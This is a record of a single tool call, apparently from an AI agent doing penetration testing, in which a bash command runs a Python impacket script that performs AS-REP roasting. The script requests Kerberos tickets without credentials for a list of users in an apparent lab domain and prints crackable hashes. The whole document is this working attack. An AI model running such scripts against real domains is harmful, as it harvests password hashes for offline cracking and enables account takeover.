# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY'\nfrom impacket.krb5.kerberosv5 import getKerberosTGT\nDOMAIN=\"NORTH.SEVENKINGDOMS.LOCAL\"; KDC=\"192.168.56.11\"\nusers=[\"brandon.stark\",\"samwell.tarly\",\"hodor\",\"arya.stark\",\"rickon.stark\",\"jeor.mormont\",\"sansa.stark\",\"sql_svc\",\"jon.snow\",\"vagrant\"]\nfor u in users:\n    try:\n        tgt, cipher, oldKey, sessionKey = getKerberosTGT(u, \"\", DOMAIN, b\"\", b\"\", b\"\", KDC, requestPAC=False)\n        raw=bytes(cipher)\n        print(\"$krb5asrep$23$%s@%s:%s$%s\" % (u, DOMAIN, raw[:16].hex(), raw[16:].hex()), flush=True)\n    except Exception as e:\n        msg=str(e)\n        tag=\"PREAUTH_REQUIRED\" if \"KDC_ERR_PREAUTH_REQUIRED\" in msg or \"Pre-authentication\" in msg else (\"NO_SUCH_USER\" if \"PRINCIPAL_UNKNOWN\" in msg else type(e).__name__)\n        print(\"USER %-16s -\u003e %s | %s\" % (u, tag, msg[:100].replace(\"\\n\",\" \")), flush=True)\nPY","identifier":"asrep_roast_retry","timeout":180}}
```

